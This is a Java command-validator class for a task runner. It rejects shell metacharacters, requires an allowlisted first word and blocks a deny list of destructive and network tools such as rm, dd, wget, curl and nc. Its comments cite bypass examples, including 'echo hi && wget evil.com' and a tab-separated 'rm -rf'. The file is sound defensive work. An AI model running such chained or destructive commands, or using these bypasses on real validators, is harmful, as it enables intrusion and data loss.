package com.example.taskrunner.util;

import java.util.Arrays;
import java.util.List;
import java.util.Set;

/**
 * Validates task commands before they're run inside an ephemeral pod.
 *
 * The original version checked dangerous patterns with command.contains("rm ")
 * style substring matching. That's bypassable just by separating words with a
 * tab or newline instead of a literal space character (e.g. "rm\t-rf"), and it
 * also let a dangerous command piggyback after an allowed one joined with
 * "&&"/";" (since the allowlist check only required an allowed word to appear
 * *somewhere* in the string, not that it was the whole command). This version
 * tokenizes on any whitespace, requires the first token to be one of a small
 * set of safe commands, and rejects shell metacharacters outright so a command
 * can't be chained, redirected, or substituted into something else.
 */
public class CommandValidator {

    private static final Set<String> DANGEROUS_WORDS = Set.of(
            "rm", "del", "format", "mkfs", "dd", "shutdown", "reboot", "halt",
            "poweroff", "init", "wget", "curl", "nc", "netcat", "ssh", "scp",
            "ftp", "useradd", "adduser", "passwd", "chmod", "chown", "kill",
            "pkill", "taskkill", "systemctl"
    );

    // A command must start with one of these to be considered at all. This is
    // an explicit allowlist rather than "contains an allowed word anywhere" --
    // the latter would let "echo hi && wget evil.com" pass just because "echo"
    // appears in it somewhere.
    private static final Set<String> ALLOWED_FIRST_WORDS = Set.of(
            "echo", "ls", "pwd", "cat", "date", "whoami", "hostname",
            "sleep", "mkdir", "touch", "cd", "grep"
    );

    // Shell metacharacters that would let an otherwise-allowed command chain
    // into, redirect into, or substitute in something else.
    private static final List<String> SHELL_METACHARACTERS =
            List.of("&", "|", ";", "`", "$", "(", ")", ">", "<");

    public static boolean isSafe(String command) {
        return getViolation(command) == null;
    }

    /** Returns a human-readable rejection reason, or null if the command is safe. */
    public static String getViolation(String command) {
        if (command == null || command.trim().isEmpty()) {
            return "Command must not be empty";
        }

        // A line break separates commands just like ";" does. Surrounding
        // whitespace (e.g. a trailing newline from a text box) is harmless.
        if (command.strip().chars().anyMatch(c -> Character.isISOControl(c) && c != '\t')) {
            return "Command must be a single line without control characters";
        }

        for (String meta : SHELL_METACHARACTERS) {
            if (command.contains(meta)) {
                return "Command may not contain '" + meta + "' (chaining/redirection is not allowed)";
            }
        }

        String[] tokens = command.trim().toLowerCase().split("\\s+");
        if (tokens.length == 0) {
            return "Command must not be empty";
        }

        for (String token : tokens) {
            // Strip trailing punctuation (e.g. a stray comma) so "rm," is still caught.
            String bare = token.replaceAll("[^a-z0-9._/-]+$", "");
            if (DANGEROUS_WORDS.contains(bare)) {
                return "Command contains a disallowed instruction: " + bare;
            }
        }

        if (!ALLOWED_FIRST_WORDS.contains(tokens[0])) {
            return "Command must start with one of: " + String.join(", ", ALLOWED_FIRST_WORDS);
        }

        return null;
    }
}
